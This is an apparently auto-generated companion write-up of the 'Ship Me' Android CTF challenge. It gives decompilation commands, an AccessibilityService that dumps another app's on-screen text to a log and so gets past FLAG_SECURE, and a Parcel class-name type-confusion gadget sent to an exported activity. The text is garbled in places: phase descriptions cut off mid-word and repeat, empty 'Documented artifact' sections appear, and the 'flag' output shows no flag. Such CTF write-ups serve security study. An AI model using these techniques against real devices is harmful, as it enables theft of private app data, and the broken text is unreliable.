# Ship Me

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91611EF8B6626DF6`
> Repository: hax1ng/the-few-chosen-ctf-2026
> Original path: misc/ship-me/README.md
> Source: https://github.com/hax1ng/the-few-chosen-ctf-2026/blob/05d15b328273d9b78e4d1a7f661c9691d075a513/misc/ship-me/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

We're handed an Android app (shipme-release.apk, ~2.1 MB, package me.ship) and told exactly how the grading harness will run it: In plain English: 1. Our submitted APK is installed with all runtime permissions auto-granted (-g). 2. The target app's main activity me.ship/.MainActivity is launched with a URI extra named package. 3. That URI's name= query parameter is the real flag (FAKE_FLAG_HERE is just a placeholder). 4. The app stores that shipment in its private, encrypted database and shows it in a hardened window. The platform (android.koth.pro) provisions an emulator, installs your APK, runs the app, and forwards any Log message tagged TFCCTF back to your session log. That log channel is the only way data leaves the box — so the whole game is "get the flag into a Log.i("TFCCTF", ...) call." Flag format is the event default <REDACTED_FLAG>'s a 2.

## Concept

Reproduce the documented solution for Ship Me and recover the flag.

## Objective

Reproduce the documented solution for Ship Me and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Initial Analysis (command 3)
- The reliable route: FLAG_SECURE protects pixels, not text

## Tools

file, jadx

## Phases

### analysis: Initial Analysis

Decode and decompile the target with the usual Android toolkit: The manifest is tiny. me.ship.MainActivity is the only interesting component and it's exported (it's the launcher activity): Exported + explicit component means any app on the device can launch it and hand it an Intent. Following the flag through the code: The DB seeds three demo packages, so the injected shipment lands at package #4. Sensitive columns are encrypted with AES-GCM under an Android Keystore key (alias ship.me.package.m

```bash
apktool d shipme-release.apk -o analysis/apktool_out
jadx  -d analysis/jadx_out   shipme-release.apk
```

**Expected:** returned Failed to take screenshot.

### analysis: Initial Analysis (command 2)

Decode and decompile the target with the usual Android toolkit: The manifest is tiny. me.ship.MainActivity is the only interesting component and it's exported (it's the launcher activity): Exported + explicit component means any app on the device can launch it and hand it an Intent. Following the flag through the code: The DB seeds three demo packages, so the injected shipment lands at package #4. Sensitive columns are encrypted with AES-GCM under an Android Keystore key (alias ship.me.package.m

Documented artifact:

**Expected:** returned Failed to take screenshot.

### analysis: Initial Analysis (command 3)

Decode and decompile the target with the usual Android toolkit: The manifest is tiny. me.ship.MainActivity is the only interesting component and it's exported (it's the launcher activity): Exported + explicit component means any app on the device can launch it and hand it an Intent. Following the flag through the code: The DB seeds three demo packages, so the injected shipment lands at package #4. Sensitive columns are encrypted with AES-GCM under an Android Keystore key (alias ship.me.package.m

```java
// MainActivity.acceptPackage(Intent)
Uri uri = intent.getParcelableExtra("package", Uri.class); // typed Parcelable lookup
intent.removeExtra("package");                              // secret wiped from the intent
PackageRequest request = PackageUriParser.INSTANCE.parse(uri);
database.createPackage(request.getName(), request.getOrigin(), ...); // name == flag
```

**Expected:** returned Failed to take screenshot.

### flag_recovery: The reliable route: FLAG_SECURE protects pixels, not text

FLAG_SECURE stops other apps from capturing the screen's pixels. It does not remove the rendered text from Android's accessibility tree — the structured description of the screen that screen readers consume. The app renders the flag into an ordinary TextView: Nothing marks that view as importantForAccessibility="no", so an enabled AccessibilityService with canRetrieveWindowContent="true" can walk the window and read the node text straight out — no screenshot, no OCR, no INJECT_EVENTS. FLAG_SECUR

```java
linearLayout.addView(text(shipment.getName(), 20.0f, R.color.white, true)); // shipment #4 == flag
```

### exfiltration: Winning path — accessibility-tree dump (companion APK)

Ship a small separate app (ctf.shipme.probe) with an AccessibilityService. Because the grading harness ran with the service enabled on the emulator, it connected and could read the target's window. The manifest and config request window content from me.ship: On each window change, recursively walk the root node and log every non-empty text/description node under the TFCCTF tag (so the platform forwards it): Then launch the exported target so its stored package list renders and fires a window eve

Documented artifact:

### exfiltration: Winning path — accessibility-tree dump (companion APK) (command 2)

Ship a small separate app (ctf.shipme.probe) with an AccessibilityService. Because the grading harness ran with the service enabled on the emulator, it connected and could read the target's window. The manifest and config request window content from me.ship: On each window change, recursively walk the root node and log every non-empty text/description node under the TFCCTF tag (so the platform forwards it): Then launch the exported target so its stored package list renders and fires a window eve

Documented artifact:

### exfiltration: Winning path — accessibility-tree dump (companion APK) (command 3)

Ship a small separate app (ctf.shipme.probe) with an AccessibilityService. Because the grading harness ran with the service enabled on the emulator, it connected and could read the target's window. The manifest and config request window content from me.ship: On each window change, recursively walk the root node and log every non-empty text/description node under the TFCCTF tag (so the platform forwards it): Then launch the exported target so its stored package list renders and fires a window eve

```java
private void dumpNode(AccessibilityNodeInfo node) {
    if (node == null) return;
    CharSequence text = node.getText();
    if (text != null && text.length() != 0) Log.i("TFCCTF", "NODE_TEXT=" + text);
    CharSequence desc = node.getContentDescription();
    if (desc != null && desc.length() != 0) Log.i("TFCCTF", "NODE_DESC=" + desc);
    for (int i = 0; i < node.getChildCount(); i++) {
        AccessibilityNodeInfo child = node.getChild(i);
        dumpNode(child);
        if (child != null) child.recycle();
    }
}

@Override public void onAccessibilityEvent(AccessibilityEvent event) {
    AccessibilityNodeInfo root = getRootInActiveWindow();
    dumpNode(root);
    if (root != null) root.recycle();
}
```

### exploitation: Intended path — Parcelable confusion PoC

exploit/ contains the full type-confusion gadget as clean Java, built by build_exploit.sh: exploit/src/ctf/shipme/exploit/MainActivity.java — builds a Bundle, marshals it to a Parcel, then patches the recorded class name ctf.shipme.exploit.BombXX → android.net.Uri$StringUri (same UTF-16 length, so the parcel stays valid), re-reads the Bundle, and fires it at me.ship/.MainActivity via replaceExtras. It then polls MediaStore for the ship-me-label-4*.png the gadget publishes and base64-dumps it ove

```java
final String decoy   = "ctf.shipme.exploit.BombXX";   // 25 chars
final String carrier = "android.net.Uri$StringUri";   // 25 chars — must match!
// marshal Bundle, then blindly rewrite the recorded UTF-16LE class name in the raw bytes
int patches = replaceUtf16Le(raw, decoy, carrier);    // expect exactly 1
```

### flag_recovery: Flag

The live session's forwarded log showed the whole package-#4 card, flag included:

**Expected:** NODE_TEXT=YOUR PACKAGES
NODE_TEXT=PACKAGE #4
NODE_TEXT=
NODE_TEXT=challenge  →  ship.me hub
NODE_TEXT=Package created through ADB
NODE_TEXT=0.0 kg
NODE_TEXT=Ready to ship

## Lessons Learned

- FLAG_SECURE guards pixels, not semantics. Screenshots, recents, and overlays are blocked, but the accessibility tree still hands out the rendered text verbatim. Secrets that must never leak should not live in ordinary UI nodes (or must be marked importantForAccessibility="no").
- Exported activities are attack surface. Any app can launch me.ship/.MainActivity and hand it an intent — that's what makes both routes possible.
- Typed getParcelableExtra(name, Class) is safer, not safe. The Parcel's recorded class name lives outside the serialization stream, so a same-length rename slips a different object graph past the type check — dangerous when the receiver stringifies attacker-controlled objects (here, Throwable gadgets
- Know your exfil channel. On these Android-KotH challenges the only data out is Log.i("TFCCTF", ...); every technique has to funnel its result through that tag.
- Repackaging the signed target fails on platforms that keep the original installed (signature conflict) — reach for a *separate* companion app instead.

## Source

- Repository: `hax1ng/the-few-chosen-ctf-2026`
- Path: `misc/ship-me/README.md`
- Commit: `05d15b328273d9b78e4d1a7f661c9691d075a513`
- URL: https://github.com/hax1ng/the-few-chosen-ctf-2026/blob/05d15b328273d9b78e4d1a7f661c9691d075a513/misc/ship-me/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
